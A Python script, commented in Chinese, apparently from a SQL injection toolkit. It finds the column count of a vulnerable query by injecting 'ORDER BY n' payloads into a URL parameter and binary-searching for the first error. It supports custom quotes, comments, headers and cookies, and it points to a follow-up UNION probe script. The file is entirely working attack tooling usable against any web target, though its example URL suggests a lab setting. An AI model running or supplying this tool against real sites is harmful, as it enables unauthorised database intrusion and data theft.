#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
列数探测（ORDER BY）—— 注入第 0 步，先知道对面回显几列
------------------------------------------------------------------
原理一句话：ORDER BY 5 报错说明"没有第 5 列"，那就说明列数 < 5。
用二分法问 log2(50) 次就能定死，比 1、2、3 一格格试快得多。
"""
import argparse, urllib.parse

def build(url, key, orig, payload, comment, quote):
    return build_inject_url(url, key, orig, payload, comment, quote)

def probe_state(r, base):
    """返回 ('error'|'ok'|'unknown', 原因)。

    status==0 = 网络失败/超时，一律 unknown。以前 is_error() 拿 len=0 去跟基线比，
    把它判成 "len-1558 报错"，二分查找会把超时当成“这一列超范围”，直接算错列数。"""
    if r is None or not getattr(r, "status", 0):
        return "unknown", "network"
    if r.status in (408, 429, 502, 503, 504):   # 超时/限流/网关错误：都不是 SQL 的证据
        return "unknown", "http%d" % r.status
    if is_db_error(r.text):
        return "error", "db-error"
    if base.status == 200 and r.status >= 500:
        return "error", "status%d" % r.status
    if base.length and abs(r.length - base.length) > max(200, base.length * 0.3):
        return "error", "len%+d" % (r.length - base.length)
    return "ok", ""

def is_error(r, base):
    """三种判据任一成立就算“报错”；网络失败不算（见 probe_state）。"""
    st, why = probe_state(r, base)
    return st == "error", why

def main():
    ap = argparse.ArgumentParser(
        description="ORDER BY 二分法探列数：注入 ORDER BY n，从 n 多大开始报错就能反推列数。",
        epilog="例：python 02_union/orderby_probe.py --url \"http://lab/vuln/get?id=1\" --param id")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认取第一个参数")
    ap.add_argument("--quote", default="'", help="闭合引号：字符型用单引号（默认），数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符，默认 -- -（MySQL）。MSSQL 用 --，PG 用 --")
    ap.add_argument("--base", help="参数的原始值，默认取 URL 里的值，没有就 1")
    ap.add_argument("--max", type=int, default=50, help="列数上限，默认 50")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    hd = parse_cli_headers(a.header, a.cookie)

    u = urllib.parse.urlparse(a.url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    key = a.param or (list(qs)[0] if qs else None)
    if not key:
        die("URL 没有参数，用 --param 指定参数名")
    orig = a.base or (qs.get(key, ["1"])[0] if qs.get(key) else "1")

    base = http(a.url, headers=hd, timeout=a.timeout)
    if base.status == 0:
        die("连不上服务器。先确认服务在跑、地址和端口没写错")
    ok("基线 %d / %dB" % (base.status, base.length))
    if guess_dbms(base.text):
        warn("基线本身就报错，判据会变糊，先修好正常请求再来")

    # 先确认引号选对了：只补闭合引号、不加注释，字符型应当直接语法错。
    # （以前加着 -- - 一起测：'1'-- - 是合法 SQL，本来就不会报错，白报一条假警）
    if a.quote:
        r0 = http(build(a.url, key, orig, "", "", a.quote), headers=hd, timeout=a.timeout, retries=1)
        e0, w0 = is_error(r0, base)
    else:
        e0 = True
    if not e0:
        warn("只加闭合引号没报错 —— 可能不是这个参数，或引号选错了（数字型试 --quote \"\"）")

    def probe_n(n):
        url_n = build(a.url, key, orig, " ORDER BY %d" % n, a.comment, a.quote)
        r = http(url_n, headers=hd, timeout=a.timeout, retries=1)
        st, w = probe_state(r, base)
        if st == "unknown":
            r = http(url_n, headers=hd, timeout=a.timeout, retries=2)
            st, w = probe_state(r, base)
        return st, w, r

    def ask(n):
        st, w, _ = probe_n(n)
        if st == "unknown":
            die("ORDER BY %d 请求网络失败/超时（不是 SQL 报错），无法判定列数。重试或加大 --timeout" % n)
        return st == "error", w

    info("二分查找：从小到大找第一个报错的 ORDER BY 序号")
    lo, hi = 1, a.max
    first_bad = None
    trace = []
    # 先把 hi 探一次，确认上界确实报错
    eb, wb = ask(hi)
    if not eb:
        n = hi
        while n <= a.max * 4:
            n *= 2
            e, w = ask(n)
            trace.append((n, e, w))
            if e:
                hi = n
                first_bad = n
                break
        if first_bad is None:
            die("ORDER BY %d 都不报错，列数超过 %d。用 union_probe.py --union-scan 的另一条路" % (n, n))
        lo = 1
    else:
        trace.append((hi, True, wb))

    while lo < hi:
        mid = (lo + hi) // 2
        e, w = ask(mid)
        trace.append((mid, e, w))
        if e:
            hi = mid
        else:
            lo = mid + 1
    first_bad = lo
    cols = first_bad - 1

    if a.json:
        json_out({"url": a.url, "param": key, "quote": a.quote,
                  "first_bad": first_bad, "columns": cols,
                  "trace": [{"n": t[0], "error": t[1], "why": t[2]} for t in trace]})
        return

    print()
    for n, e, w in trace:
        print("  %s ORDER BY %-3d %s %s" % (DIM, n, "报错" if e else "正常", w + RESET))
    print()
    if cols > 0:
        ok("列数 = %d（ORDER BY %d 开始报错）" % (cols, first_bad))
        info("下一步：python 02_union/union_probe.py --url \"%s\" --param %s --cols %d" % (a.url, key, cols))
    else:
        bad("ORDER BY 1 就报错：多半是引号选错了。数字型注入要写 --quote \"\"（空字符串）")
        info("字符型写 --quote \"'\"，数字型写 --quote \"\"")

if __name__ == "__main__":
    main()
